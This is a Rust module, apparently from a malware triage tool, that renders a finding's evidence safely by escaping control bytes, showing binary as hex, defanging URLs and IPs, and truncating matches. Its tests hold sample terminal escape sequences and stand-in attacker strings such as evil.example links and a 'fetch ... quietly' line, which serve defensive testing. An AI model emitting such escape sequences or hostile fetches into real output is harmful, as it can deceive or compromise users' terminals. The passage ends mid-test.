//! The evidence behind a finding: what matched, where, and the bytes around
//! it, written so that it is safe to print.
//!
//! What a rule matches comes from the file under triage, so none of it is
//! printed as it is. Every line this module writes is printable ASCII:
//!
//! - a byte outside printable ASCII is written as an escape (`\n`, `\x1b`),
//!   so no control character or terminal escape sequence reaches the screen
//!   or the report file;
//! - content that is not text is shown as hex, with the printable
//!   characters beside it;
//! - URLs, domains and IP addresses are defanged (`hxxp://`, `[.]`, `[:]`),
//!   so nothing in the report is a working link;
//! - a match and its context are cut to a fixed length, and every cut is
//!   marked.

use crate::finding::Finding;
use crate::report::Style;
use regex::Regex;
use std::fmt::Write;
use std::sync::LazyLock;

/// Matches shown under one finding.
pub const SHOWN: usize = 3;
/// Matches kept for one finding.
pub const KEPT: usize = 8;
/// Bytes of one match that are kept and shown.
pub const MATCH_MAX: usize = 128;
/// Bytes of context kept and shown on each side of a match.
pub const CONTEXT: usize = 32;
/// Characters of a rule's pattern that are shown.
pub const PATTERN_MAX: usize = 200;
/// Bytes on one line of the hex view.
const ROW: usize = 16;

/// Where a match is.
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum Place {
    /// At this offset of the file.
    File { offset: u64 },
    /// In content found inside the file, under this name. The offset, when
    /// known, is an offset in that content.
    Inner { label: String, offset: Option<u64> },
    /// In text that has no offset in the file. The label says how the text
    /// was obtained.
    Derived { label: String },
    /// In text a decoder rebuilt from `len` bytes at `offset` of the file.
    /// `how` names the decoder; `bytes` are the first of the bytes it read,
    /// at most [`MATCH_MAX`].
    Decoded {
        how: String,
        offset: u64,
        len: u64,
        bytes: Vec<u8>,
    },
}

impl Place {
    /// The place of text that `how` rebuilt from `len` bytes at `offset`
    /// of `data`.
    pub fn decoded(data: &[u8], how: &str, offset: u64, len: u64) -> Place {
        let start = usize::try_from(offset).map_or(data.len(), |o| o.min(data.len()));
        let end =
            usize::try_from(len).map_or(data.len(), |l| start.saturating_add(l).min(data.len()));
        Place::Decoded {
            how: how.to_string(),
            offset,
            len: (end - start) as u64,
            bytes: data[start..end.min(start + MATCH_MAX)].to_vec(),
        }
    }
}

/// One match: its bytes, its place and the bytes around it.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Match {
    /// The part of the rule that matched, when a rule has several: a YARA
    /// pattern's identifier, a building block of the script check.
    pub part: String,
    pub place: Place,
    /// True when the text is stored at its place as UTF-16LE.
    pub wide: bool,
    /// Length of the whole match in bytes.
    pub len: usize,
    /// The first bytes of the match, at most [`MATCH_MAX`]. For a place in
    /// the file these are the file's bytes; elsewhere, the text the rule read.
    pub bytes: Vec<u8>,
    /// At most [`CONTEXT`] bytes before the match and after it.
    pub before: Vec<u8>,
    pub after: Vec<u8>,
    /// True when more bytes exist beyond `before`, and beyond `after`.
    pub more_before: bool,
    pub more_after: bool,
    /// True for a field or structure a check read, as against the match of
    /// a pattern. It is shown as "read", not "match".
    pub read: bool,
}

/// A place in the file a check read, before its bytes are copied.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Spot {
    pub part: String,
    pub offset: usize,
    pub len: usize,
    pub wide: bool,
    pub read: bool,
}

/// What a line of a finding's evidence says, when it is not bytes.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Fact {
    /// A value the check measured, with the limit it was held against.
    Measured,
    /// A field or structure the check read.
    Read,
}

/// What a finding rests on.
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct Evidence {
    /// The rule that matched, in words, when the finding's source does not
    /// say enough.
    pub by: Option<String>,
    /// The rule's own pattern, when it has one, and its line in its file.
    pub pattern: Option<String>,
    pub line: Option<usize>,
    pub matches: Vec<Match>,
    /// Places a check read; [`Evidence::fill`] turns them into matches.
    pub spots: Vec<Spot>,
    /// A sentence for a finding that has no bytes to show.
    pub note: Option<String>,
    /// What a check measured or read, one line each, in the order noted.
    pub facts: Vec<(Fact, String)>,
}

impl Match {
    /// The match at `offset` of `data`, `len` bytes long, with its context.
    pub fn in_file(data: &[u8], part: &str, offset: usize, len: usize, wide: bool) -> Match {
        let start = offset.min(data.len());
        let end = start.saturating_add(len).min(data.len());
        let from = start.saturating_sub(CONTEXT);
        let to = end.saturating_add(CONTEXT).min(data.len());
        Match {
            part: part.to_string(),
            place: Place::File {
                offset: offset as u64,
            },
            wide,
            len: end - start,
            bytes: data[start..end.min(start + MATCH_MAX)].to_vec(),
            before: data[from..start].to_vec(),
            after: data[end..to].to_vec(),
            more_before: from > 0,
            more_after: to < data.len(),
            read: false,
        }
    }

    /// The match at `range` of `line`, a string that is not in the file as
    /// it stands: the rest of the string is its context.
    pub fn in_text(line: &[u8], range: std::ops::Range<usize>, place: Place, wide: bool) -> Match {
        let start = range.start.min(line.len());
        let end = range.end.clamp(start, line.len());
        let from = start.saturating_sub(CONTEXT);
        let to = end.saturating_add(CONTEXT).min(line.len());
        Match {
            part: String::new(),
            place,
            wide,
            len: end - start,
            bytes: line[start..end.min(start + MATCH_MAX)].to_vec(),
            before: line[from..start].to_vec(),
            after: line[end..to].to_vec(),
            more_before: from > 0,
            more_after: to < line.len(),
            read: false,
        }
    }

    fn in_the_file(&self) -> bool {
        matches!(self.place, Place::File { .. })
    }

    /// The match as the text a rule read: for UTF-16LE in the file, the
    /// low byte of each character.
    fn text(&self) -> Vec<u8> {
        if self.wide && self.in_the_file() {
            self.bytes.iter().step_by(2).copied().collect()
        } else {
            self.bytes.clone()
        }
    }
}

/// What a check calls the content it was given, when that is content found
/// inside the file and not the file itself. The check does not know the
/// content's name; [`Evidence::inside`] puts the name in this one's place.
pub const HERE: &str = "the content this finding is in";

impl Evidence {
    /// The finding was made on `content`, found inside the file under the
    /// name `label`: every place noted as an offset is an offset in that
    /// content, so its bytes are copied from there and shown under the name.
    pub fn inside(&mut self, label: &str, content: &[u8]) {
        for m in &mut self.matches {
            if let Place::Inner { label: named, .. } = &mut m.place
                && named == HERE
            {
                *named = label.to_string();
            }
        }
        for spot in self.spots.drain(..) {
            if self.matches.len() < KEPT {
                let start = spot.offset.min(content.len());
                let mut m = Match::in_text(
                    content,
                    start..start.saturating_add(spot.len),
                    Place::Inner {
                        label: label.to_string(),
                        offset: Some(spot.offset as u64),
                    },
                    spot.wide,
                );
                m.part = spot.part;
                m.read = spot.read;
                self.matches.push(m);
            }
        }
    }

    /// Copy from `data` the bytes of every place a check noted.
    pub fn fill(&mut self, data: &[u8]) {
        for spot in self.spots.drain(..) {
            if self.matches.len() < KEPT {
                let mut m = Match::in_file(data, &spot.part, spot.offset, spot.len, spot.wide);
                m.read = spot.read;
                self.matches.push(m);
            }
        }
    }
}

fn is_text_byte(b: u8) -> bool {
    (0x20..=0x7e).contains(&b) || matches!(b, b'\t' | b'\n' | b'\r')
}

/// Bytes as printable ASCII. A backslash, a double quote and every byte
/// outside printable ASCII become an escape, so the result holds no control
/// character, no terminal escape sequence and no character outside ASCII.
pub fn escape(bytes: &[u8]) -> String {
    let mut out = String::with_capacity(bytes.len() + 8);
    for &b in bytes {
        match b {
            b'\\' => out.push_str("\\\\"),
            b'"' => out.push_str("\\\""),
            b'\n' => out.push_str("\\n"),
            b'\r' => out.push_str("\\r"),
            b'\t' => out.push_str("\\t"),
            0x20..=0x7e => out.push(b as char),
            _ => {
                let _ = write!(out, "\\x{b:02x}");
            }
        }
    }
    out
}

/// Last labels of dotted names that are file names, not domains. None of
/// them is a top-level domain. A name that ends in anything else is treated
/// as a domain: there is no list of top-level domains here, and a name
/// defanged without need is the safe mistake.
const FILE_ENDINGS: [&str; 80] = [
    "exe", "dll", "sys", "ocx", "drv", "scr", "cpl", "msi", "lnk", "bat", "cmd", "ps1", "psm1",
    "vbs", "vbe", "js", "jse", "wsf", "hta", "chm", "hlp", "jar", "txt", "log", "dat", "bin",
    "tmp", "ini", "cfg", "conf", "inf", "xml", "json", "yml", "yaml", "toml", "csv", "htm", "html",
    "php", "asp", "aspx", "jsp", "css", "doc", "docx", "xls", "xlsx", "ppt", "pptx", "pdf", "rtf",
    "png", "jpg", "jpeg", "gif", "bmp", "ico", "pdb", "lib", "obj", "bak", "rels", "dotm", "docm",
    "xlsm", "pptm", "dotx", "xltx", "xlsb", "xlam", "ppam", "gz", "tgz", "tar", "rar", "iso",
    "img", "plist", "dylib",
];

static SCHEME: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"(?i)(?:https?|ftp)://").expect("scheme pattern"));
/// Two or more labels joined by full stops.
static DOTTED: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)[a-z0-9](?:[a-z0-9-]*[a-z0-9])?(?:\.[a-z0-9](?:[a-z0-9-]*[a-z0-9])?)+")
        .expect("dotted-name pattern")
});
/// Text that could be an IPv6 address; [`is_ipv6`] decides.
static COLONS: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)(?:[0-9a-f]{0,4}:){2,7}(?:[0-9a-f]{1,4}|(?:[0-9]{1,3}\.){3}[0-9]{1,3})?")
        .expect("address pattern")
});

/// Four numbers from 0 to 255, joined by full stops.
fn is_ipv4(text: &str) -> bool {
    let labels: Vec<&str> = text.split('.').collect();
    labels.len() == 4
        && labels
            .iter()
            .all(|l| l.bytes().all(|b| b.is_ascii_digit()) && l.parse::<u8>().is_ok())
}

/// An IPv6 address as text: eight groups of hex digits, or fewer around one
/// `::`, the last two of them written as an IPv4 address if it likes.
fn is_ipv6(text: &str) -> bool {
    let halves: Vec<&str> = text.split("::").collect();
    if halves.len() > 2 {
        return false;
    }
    let mut groups = 0;
    for (h, half) in halves.iter().enumerate() {
        if half.is_empty() {
            continue;
        }
        let parts: Vec<&str> = half.split(':').collect();
        for (i, part) in parts.iter().enumerate() {
            let last = h + 1 == halves.len() && i + 1 == parts.len();
            if last && part.contains('.') {
                if !is_ipv4(part) {
                    return false;
                }
                groups += 2;
            } else if (1..=4).contains(&part.len()) && part.bytes().all(|b| b.is_ascii_hexdigit()) {
                groups += 1;
            } else {
                return false;
            }
        }
    }
    if halves.len() == 2 {
        groups <= 7
    } else {
        groups == 8
    }
}

fn is_alnum(b: Option<&u8>) -> bool {
    b.is_some_and(u8::is_ascii_alphanumeric)
}

/// True when a dotted name is an IPv4 address or could be a domain.
fn defang_dotted(text: &str, start: usize, name: &str) -> bool {
    let labels: Vec<&str> = name.split('.').collect();
    let last = labels[labels.len() - 1];
    if labels.iter().all(|l| l.bytes().all(|b| b.is_ascii_digit())) {
        return is_ipv4(name);
    }
    let could_be_tld = (2..=24).contains(&last.len())
        && (last.bytes().all(|b| b.is_ascii_alphabetic())
            || last.to_ascii_lowercase().starts_with("xn--"));
    if !could_be_tld {
        return false;
    }
    // In a URL, or after the @ of an address, the name is a host whatever
    // it ends in.
    let before = &text.as_bytes()[..start];
    if before.ends_with(b"://") || before.ends_with(b"@") {
        return true;
    }
    !FILE_ENDINGS.contains(&last.to_ascii_lowercase().as_str())
}

/// Make the URLs, domains and IP addresses in `text` unusable as links:
/// `http://` becomes `hxxp://`, and the full stops of a domain or an IPv4
/// address and the colons of an IPv6 address are put in brackets.
///
/// `text` is printable ASCII.
pub fn defang(text: &str) -> String {
    // Schemes: the letters after the first become x, in their own case.
    let mut schemes = String::with_capacity(text.len() + 16);
    let mut last = 0;
    for m in SCHEME.find_iter(text) {
        schemes.push_str(&text[last..m.start()]);
        let word = m.as_str();
        let swap = if word.as_bytes()[0].eq_ignore_ascii_case(&b'h') {
            1..3
        } else {
            1..2
        };
        for (i, c) in word.char_indices() {
            schemes.push(match c {
                _ if !swap.contains(&i) => c,
                c if c.is_ascii_uppercase() => 'X',
                _ => 'x',
            });
        }
        last = m.end();
    }
    schemes.push_str(&text[last..]);

    // Domains and IPv4 addresses.
    let mut dotted = String::with_capacity(schemes.len() + 16);
    let mut last = 0;
    for m in DOTTED.find_iter(&schemes) {
        dotted.push_str(&schemes[last..m.start()]);
        if defang_dotted(&schemes, m.start(), m.as_str()) {
            dotted.push_str(&m.as_str().replace('.', "[.]"));
        } else {
            dotted.push_str(m.as_str());
        }
        last = m.end();
    }
    dotted.push_str(&schemes[last..]);

    // IPv6 addresses.
    let mut out = String::with_capacity(dotted.len() + 16);
    let mut last = 0;
    for m in COLONS.find_iter(&dotted) {
        let bytes = dotted.as_bytes();
        let alone = !is_alnum(m.start().checked_sub(1).and_then(|i| bytes.get(i)))
            && !is_alnum(bytes.get(m.end()));
        // An IPv4 tail was bracketed by the pass above.
        let plain = m.as_str().replace("[.]", ".");
        if alone && is_ipv6(&plain) {
            out.push_str(&dotted[last..m.start()]);
            out.push_str(&m.as_str().replace(':', "[:]"));
            last = m.end();
        }
    }
    out.push_str(&dotted[last..]);
    out
}

/// A rule's own text as printable ASCII. A backslash stays as it is, so a
/// pattern reads as it was written; a byte outside printable ASCII becomes
/// an escape.
fn plain(bytes: &[u8]) -> String {
    let mut out = String::with_capacity(bytes.len());
    for &b in bytes {
        match b {
            0x20..=0x7e => out.push(b as char),
            _ => {
                let _ = write!(out, "\\x{b:02x}");
            }
        }
    }
    out
}

/// Bytes as text that is safe to print: defanged and escaped.
///
/// Each run of printable characters is defanged as the file has it, before
/// anything is escaped: an escape put in front of a name or an address
/// (`\n10.0.0.1`) would otherwise read as part of it.
pub fn shown(bytes: &[u8]) -> String {
    let printable = |b: u8| (0x20..=0x7e).contains(&b);
    let mut out = String::with_capacity(bytes.len() + 16);
    for run in bytes.chunk_by(|&a, &b| printable(a) == printable(b)) {
        match std::str::from_utf8(run) {
            Ok(text) if printable(run[0]) => out.push_str(&escape(defang(text).as_bytes())),
            _ => out.push_str(&escape(run)),
        }
    }
    out
}

/// One line of the hex view: the offset, the bytes in hex, and the
/// printable characters, defanged, with `?` for every other byte. `marked`
/// puts `>` in front: the line holds bytes of the match.
fn hex_row(offset: u64, bytes: &[u8], marked: bool) -> String {
    let mut hex = String::with_capacity(ROW * 3 + 2);
    for i in 0..ROW {
        if i == ROW / 2 {
            hex.push(' ');
        }
        match bytes.get(i) {
            Some(b) => {
                let _ = write!(hex, "{b:02x} ");
            }
            None => hex.push_str("   "),
        }
    }
    let side: String = bytes
        .iter()
        .map(|&b| {
            if (0x20..=0x7e).contains(&b) {
                b as char
            } else {
                '?'
            }
        })
        .collect();
    format!(
        "{} {offset:08X}  {hex} |{}|",
        if marked { '>' } else { ' ' },
        defang(&side)
    )
}

/// The hex view of `bytes`, which start at `offset`. Lines that hold a byte
/// of `mark` (a range of `bytes`) are marked.
pub fn hex_view(offset: u64, bytes: &[u8], mark: std::ops::Range<usize>) -> Vec<String> {
    bytes
        .chunks(ROW)
        .enumerate()
        .map(|(i, row)| {
            let (from, to) = (i * ROW, i * ROW + row.len());
            hex_row(
                offset + from as u64,
                row,
                from < mark.end && mark.start < to,
            )
        })
        .collect()
}

fn count(n: usize, word: &str) -> String {
    let plural = if word.ends_with("ch") { "es" } else { "s" };
    format!("{n} {word}{}", if n == 1 { "" } else { plural })
}

/// Where a match is, in words.
fn place_line(m: &Match) -> String {
    let stored = if m.wide {
        "stored as UTF-16LE, two bytes a character"
    } else {
        ""
    };
    let join = |head: String| {
        if stored.is_empty() {
            head
        } else {
            format!("{head}, {stored}")
        }
    };
    match &m.place {
        Place::File { offset } => join(format!("file offset 0x{offset:X} ({offset})")),
        Place::Inner {
            label,
            offset: Some(offset),
        } => join(format!(
            "inside {}, offset 0x{offset:X} ({offset}) of that content",
            shown(label.as_bytes())
        )),
        Place::Inner {
            label,
            offset: None,
        } => format!("inside {}", shown(label.as_bytes())),
        Place::Derived { label } => format!(
            "no offset in the file: text from {}",
            shown(label.as_bytes())
        ),
        Place::Decoded { how, .. } => format!(
            "not in the file as it stands: text {}",
            shown(how.as_bytes())
        ),
    }
}

/// The bytes a decoder read to rebuild a match: where they are, and what
/// they are. Lines without indent, the first headed `from`.
fn source_lines(offset: u64, len: u64, bytes: &[u8]) -> Vec<String> {
    let cut = (bytes.len() as u64) < len;
    let size = if cut {
        format!(
            "{}, cut: the first {} shown",
            count(len as usize, "byte"),
            bytes.len()
        )
    } else {
        count(len as usize, "byte")
    };
    let head = format!("  from     {size} at file offset 0x{offset:X} ({offset})");
    if bytes.is_empty() {
        vec![format!("{head}: no bytes there")]
    } else if bytes.iter().copied().all(is_text_byte) {
        let more = if cut { "..." } else { "" };
        vec![format!("{head}: \"{}{more}\"", shown(bytes))]
    } else {
        let mut lines = vec![format!("{head}, not text:")];
        for row in hex_view(offset, bytes, 0..0) {
            lines.push(format!("           {row}"));
        }
        if cut {
            lines.push("             ...".to_string());
        }
        lines
    }
}

/// The lines for one match, without indent.
fn match_lines(m: &Match, number: usize) -> Vec<String> {
    let mut lines = Vec::new();
    let text = m.text();
    let cut = m.bytes.len() < m.len;
    let binary = !text.iter().copied().all(is_text_byte);
    let part = if m.part.is_empty() {
        String::new()
    } else {
        format!(" {}", shown(m.part.as_bytes()))
    };
    let size = if cut {
        format!(
            "{}, cut: the first {} shown",
            count(m.len, "byte"),
            m.bytes.len()
        )
    } else {
        count(m.len, "byte")
    };
    let word = if m.read { "read" } else { "match" };
    // Bytes that are not text are drawn as hex where they have an offset:
    // in the file, or in content found inside it.
    let base = match &m.place {
        Place::File { offset } => Some(*offset),
        Place::Inner {
            offset: Some(offset),
            ..
        } => Some(*offset),
        _ => None,
    };
    if m.len == 0 && m.read {
        lines.push(format!(
            "{word} {number}{part}: no bytes there (the content ends before it)"
        ));
    } else if m.len == 0 {
        lines.push(format!(
            "{word} {number}{part}: empty (the pattern matched no characters)"
        ));
    } else if binary {
        lines.push(format!(
            "{word} {number}{part}: not text, {size}; {}",
            if base.is_some() {
                "the lines marked > below"
            } else {
                "written with escapes below"
            }
        ));
    } else {
        lines.push(format!(
            "{word} {number}{part}: \"{}\"  ({size})",
            shown(&text)
        ));
    }
    lines.push(format!("  at       {}", place_line(m)));
    if let Place::Decoded {
        offset, len, bytes, ..
    } = &m.place
    {
        lines.extend(source_lines(*offset, *len, bytes));
    }

    // The file's own bytes as hex when they are not text; text otherwise.
    let window_is_text = m
        .before
        .iter()
        .chain(&m.bytes)
        .chain(&m.after)
        .copied()
        .all(is_text_byte);
    if let (Some(offset), false) = (base, window_is_text) {
        let mut rows = Vec::new();
        if m.more_before {
            rows.push("  ...".to_string());
        }
        let start = offset.saturating_sub(m.before.len() as u64);
        let mut head = m.before.clone();
        head.extend_from_slice(&m.bytes);
        let mark = m.before.len()..head.len();
        if cut {
            rows.extend(hex_view(start, &head, mark));
            rows.push(format!(
                "  ... {} of {} not shown ...",
                count(m.len - m.bytes.len(), "byte"),
                if m.read { "what was read" } else { "the match" }
            ));
            rows.extend(hex_view(offset + m.len as u64, &m.after, 0..0));
        } else {
            head.extend_from_slice(&m.after);
            rows.extend(hex_view(start, &head, mark));
        }
        if m.more_after {
            rows.push("  ...".to_string());
        }
        for (i, row) in rows.into_iter().enumerate() {
            lines.push(format!(
                "  {} {row}",
                if i == 0 { "context" } else { "       " }
            ));
        }
    } else {
        let mut context = String::new();
        if m.more_before {
            context.push_str("...");
        }
        context.push_str(&shown(&m.before));
        context.push_str(">>");
        context.push_str(&shown(&text));
        if cut {
            context.push_str("...");
        }
        context.push_str("<<");
        context.push_str(&shown(&m.after));
        if m.more_after {
            context.push_str("...");
        }
        lines.push(format!("  context  {context}"));
    }
    lines
}

/// The evidence lines for one finding, each indented by `indent` spaces.
pub fn render(style: Style, f: &Finding, indent: usize) -> String {
    let mut lines: Vec<String> = Vec::new();
    let evidence = f.evidence.as_deref();
    let by = match (
        evidence.and_then(|e| e.by.as_deref()),
        f.source.split_once(':'),
    ) {
        (Some(by), _) => plain(by.as_bytes()),
        (None, Some(("rules", file))) => match evidence.and_then(|e| e.line) {
            Some(line) => format!("rule at {}:{line}", escape(file.as_bytes())),
            None => format!("rule in {}", escape(file.as_bytes())),
        },
        (None, Some(("check", name))) => format!("check {}", escape(name.as_bytes())),
        (None, _) => escape(f.source.as_bytes()),
    };
    match evidence.and_then(|e| e.pattern.as_deref()) {
        Some(pattern) => {
            let short = crate::util::truncate_chars(pattern, PATTERN_MAX);
            let cut = if short.len() < pattern.len() {
                " (cut)"
            } else {
                ""
            };
            lines.push(format!(
                "matched by  {by}, pattern {}{cut}",
                defang(&plain(short.as_bytes()))
            ));
        }
        None => lines.push(format!("matched by  {by}")),
    }
    let facts = evidence.map(|e| e.facts.as_slice()).unwrap_or_default();
    for (fact, text) in facts {
        let label = match fact {
            Fact::Measured => "measured  ",
            Fact::Read => "read      ",
        };
        lines.push(format!("{label}  {}", shown(text.as_bytes())));
    }
    let matches = evidence.map(|e| e.matches.as_slice()).unwrap_or_default();
    for (i, m) in matches.iter().take(SHOWN).enumerate() {
        lines.extend(match_lines(m, i + 1));
    }
    if let Some(note) = evidence.and_then(|e| e.note.as_deref()) {
        lines.push(shown(note.as_bytes()));
    } else if matches.is_empty() && facts.is_empty() {
        lines.push(
            "no bytes to show: this check reads the file's structure, and the line above says what it read"
                .to_string(),
        );
    }
    let shown_now = matches.len().min(SHOWN);
    if f.source.starts_with("rules:") && f.hits > shown_now as u64 {
        lines.push(format!(
            "{} matched; {} shown",
            count(f.hits as usize, "string"),
            count(shown_now, "match")
        ));
    } else if matches.len() > shown_now {
        let word = if matches.iter().all(|m| m.read) {
            "more place"
        } else {
            "more match"
        };
        lines.push(format!(
            "{} not shown",
            count(matches.len() - shown_now, word)
        ));
    }

    let mut out = String::new();
    for line in lines {
        let _ = writeln!(out, "{:indent$}{}", "", style.dim(&line));
    }
    out
}

/// The line that explains the evidence, printed once under the header.
pub fn legend() -> String {
    format!(
        "evidence: up to {SHOWN} matches or reads a finding. Each is cut at {MATCH_MAX} bytes and its context\n\
         at {CONTEXT} bytes a side; each cut is marked. Bytes that are not printable are escaped or\n\
         shown as hex. Links are defanged: hxxp://, [.] and [:]."
    )
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::severity::Severity;

    /// True when a line can be printed anywhere: printable ASCII only.
    fn printable(text: &str) -> bool {
        text.bytes()
            .all(|b| (0x20..=0x7e).contains(&b) || b == b'\n')
    }

    #[test]
    fn escape_leaves_no_control_or_non_ascii_byte() {
        assert_eq!(escape(b"plain text 123"), "plain text 123");
        assert_eq!(
            escape(b"a\\b\"c\nd\re\tf\0g"),
            "a\\\\b\\\"c\\nd\\re\\tf\\x00g"
        );
        // Every byte value, one after another: the result is printable ASCII.
        let all: Vec<u8> = (0..=255u8).collect();
        let text = escape(&all);
        assert!(printable(&text) && !text.contains('\n'), "{text}");
        assert!(text.contains("\\x1b") && text.contains("\\x7f") && text.contains("\\xff"));
    }

    #[test]
    fn escape_disarms_terminal_escape_sequences() {
        // Colour, cursor movement, clear screen, set the window title, a
        // hyperlink, and the one-byte forms (CSI 0x9b, OSC 0x9d, bell).
        let hostile: [&[u8]; 7] = [
            b"\x1b[31mred\x1b[0m",
            b"\x1b[2J\x1b[H",
            b"\x1b]0;title\x07",
            b"\x1b]8;;http://evil.example\x1b\\click\x1b]8;;\x1b\\",
            b"\x9b31m",
            b"\x9d0;t\x9c",
            b"back\x08\x08\x08\x08over\x7f",
        ];
        for bytes in hostile {
            let text = shown(bytes);
            assert!(printable(&text), "{text}");
            assert!(!text.contains('\x1b') && !text.contains('\x07'));
        }
        assert_eq!(shown(b"\x1b[31mred"), "\\x1b[31mred");
        // UTF-8 that changes how a line reads (right-to-left override) is
        // escaped byte by byte.
        assert_eq!(shown("a\u{202e}b".as_bytes()), "a\\xe2\\x80\\xaeb");
    }

    #[test]
    fn urls_are_defanged() {
        assert_eq!(
            defang("get http://files.example.test/a?b=1 now"),
            "get hxxp://files[.]example[.]test/a?b=1 now"
        );
        assert_eq!(
            defang("HTTPS://Files.Example.TEST"),
            "HXXPS://Files[.]Example[.]TEST"
        );
        assert_eq!(defang("Https://a.example"), "Hxxps://a[.]example");
        assert_eq!(
            defang("ftp://ftp.example.test/x"),
            "fxp://ftp[.]example[.]test/x"
        );
        // A host is a host whatever it ends in, and so is a host with a
        // port, a user or an address in place of a name.
        assert_eq!(defang("http://update.exe/x"), "hxxp://update[.]exe/x");
        assert_eq!(
            defang("http://user@host.example:8080/"),
            "hxxp://user@host[.]example:8080/"
        );
        assert_eq!(
            defang("http://192.0.2.7:443/a"),
            "hxxp://192[.]0[.]2[.]7:443/a"
        );
        assert_eq!(
            defang("http://[2001:db8::1]:8080/"),
            "hxxp://[2001[:]db8[:][:]1]:8080/"
        );
    }

    #[test]
    fn domains_are_defanged_and_file_names_are_left() {
        assert_eq!(defang("c2.example.test"), "c2[.]example[.]test");
        assert_eq!(defang("mail to a.b@mx.example"), "mail to a.b@mx[.]example");
        assert_eq!(defang("xn--bcher-kva.example"), "xn--bcher-kva[.]example");
        assert_eq!(defang("host.xn--p1ai"), "host[.]xn--p1ai");
        assert_eq!(
            defang("command.com and readme.zip"),
            "command[.]com and readme[.]zip"
        );
        // File names keep their full stop.
        for name in [
            "kernel32.dll",
            "cmd.exe",
            "notes.txt",
            "Report.DOCX",
            "a.b.sys",
            "word/_rels/settings.xml.rels",
            "normal.dotm",
            "book.xlsm",
            "logs.tar.gz",
            "inner.gz",
            "Info.plist",
            "libz.dylib",
        ] {
            assert_eq!(defang(name), name);
        }
        // An ending that is a top-level domain too is not on the list.
        assert_eq!(defang("c2.example.so"), "c2[.]example[.]so");
        assert_eq!(defang("files.example.cab"), "files[.]example[.]cab");
        // A dotted name that could be a domain is defanged: there is no
        // list of top-level domains to tell it from one.
        assert_eq!(defang("System.Net.WebClient"), "System[.]Net[.]WebClient");
        // Not names: versions, numbers, single labels, trailing stops.
        for text in [
            "version 1.2.3",
            "3.14",
            "localhost",
            "end. Next",
            "a.b1",
            "x.y",
        ] {
            assert_eq!(defang(text), text, "{text}");
        }
    }

    #[test]
    fn ip_addresses_are_defanged() {
        assert_eq!(defang("192.0.2.7"), "192[.]0[.]2[.]7");
        assert_eq!(defang("to 10.0.0.1:8080."), "to 10[.]0[.]0[.]1:8080.");
        // Four numbers that are not an address.
        assert_eq!(defang("10.0.19041.1"), "10.0.19041.1");
        assert_eq!(defang("1.2.3.4.5"), "1.2.3.4.5");
        assert_eq!(
            defang("2001:0db8:0000:0000:0000:ff00:0042:8329"),
            "2001[:]0db8[:]0000[:]0000[:]0000[:]ff00[:]0042[:]8329"
        );
        assert_eq!(defang("fe80::1 and ::1"), "fe80[:][:]1 and [:][:]1");
        assert_eq!(defang("::ffff:192.0.2.7"), "[:][:]ffff[:]192[.]0[.]2[.]7");
        // Colons that are not an address: a time, a MAC address, a scope.
        for text in [
            "12:34:56",
            "00:1a:2b:3c:4d:5e",
            "std::vector",
            "Foo::bar",
            "C:\\x",
        ] {
            assert_eq!(defang(text), text, "{text}");
        }
    }

    #[test]
    fn ipv6_addresses_are_told_from_other_colons() {
        for yes in [
            "::",
            "::1",
            "fe80::",
            "2001:db8::1",
            "1:2:3:4:5:6:7:8",
            "1:2:3:4:5:6:7::",
            "::ffff:192.0.2.7",
            "64:ff9b::192.0.2.7",
            "1:2:3:4:5:6:192.0.2.7",
        ] {
            assert!(is_ipv6(yes), "{yes}");
        }
        for no in [
            "",
            ":",
            ":::",
            "1:2",
            "12:34:56",
            "1:2:3:4:5:6:7",
            "1:2:3:4:5:6:7:8:9",
            "1::2::3",
            "1:2:3:4:5:6:7:8::",
            "12345::1",
            "g::1",
            ":1:2:3:4:5:6:7",
            "::192.0.2.777",
            "192.0.2.7::1",
        ] {
            assert!(!is_ipv6(no), "{no}");
        }
    }

    #[test]
    fn an_escape_next_to_a_name_or_an_address_does_not_hide_it() {
        assert_eq!(
            shown(b"a\n10.66.1.5\ncmd.exe"),
            "a\\n10[.]66[.]1[.]5\\ncmd.exe"
        );
        assert_eq!(shown(b"\tevil.example\x00"), "\\tevil[.]example\\x00");
        assert_eq!(shown(b"\xffhttp://a.example"), "\\xffhxxp://a[.]example");
        // A backslash and a quote of the file's own are escaped after.
        assert_eq!(
            shown(b"C:\\new.example.com \"x\""),
            "C:\\\\new[.]example[.]com \\\"x\\\""
        );
    }

    #[test]
    fn escaped_text_is_defanged_too() {
        assert_eq!(
            shown(b"\x1b[1mhttp://evil.example/\x07\xff"),
            "\\x1b[1mhxxp://evil[.]example/\\x07\\xff"
        );
        assert_eq!(
            shown(b"line\nhttp://a.example\r\n"),
            "line\\nhxxp://a[.]example\\r\\n"
        );
    }

    #[test]
    fn the_hex_view_shows_bytes_and_printable_characters() {
        let mut data = vec![0u8, 1, 2, 0x1b];
        data.extend_from_slice(b"MZ\x90\x00http://a.example");
        data.extend_from_slice(&[0xff; 6]);
        let rows = hex_view(0x1FF8, &data, 4..8);
        assert_eq!(
            rows,
            [
                "> 00001FF8  00 01 02 1b 4d 5a 90 00  68 74 74 70 3a 2f 2f 61  |????MZ??hxxp://a|",
                "  00002008  2e 65 78 61 6d 70 6c 65  ff ff ff ff ff ff        |.example??????|",
            ]
        );
        assert!(rows.iter().all(|r| printable(r)));
        // A domain inside one line is defanged there as well, and bytes
        // that are not printable never draw a full stop between two names.
        let rows = hex_view(0, b"evil.example\x00evil\x00com", 0..0);
        assert!(rows[0].ends_with("|evil[.]example?evi|"), "{}", rows[0]);
        assert!(rows[1].ends_with("|l?com|"), "{}", rows[1]);
        assert!(hex_view(0, b"", 0..0).is_empty());
    }

    fn finding(source: &str, evidence: Option<Evidence>) -> Finding {
        Finding {
            severity: Severity::High,
            category: "url".into(),
            description: "URL".into(),
            hits: 1,
            sample: String::new(),
            samples: Vec::new(),
            source: source.into(),
            new: false,
            evidence: evidence.map(Box::new),
        }
    }

    fn text_of(f: &Finding) -> String {
        render(Style { color: false }, f, 0)
    }

    #[test]
    fn a_text_match_is_shown_with_its_place_and_context() {
        let data = b"first line\nfetch http://files.example.test/a.bin quietly\nlast line\n";
        let at = 17;
        let m = Match::in_file(data, "", at, 31, false);
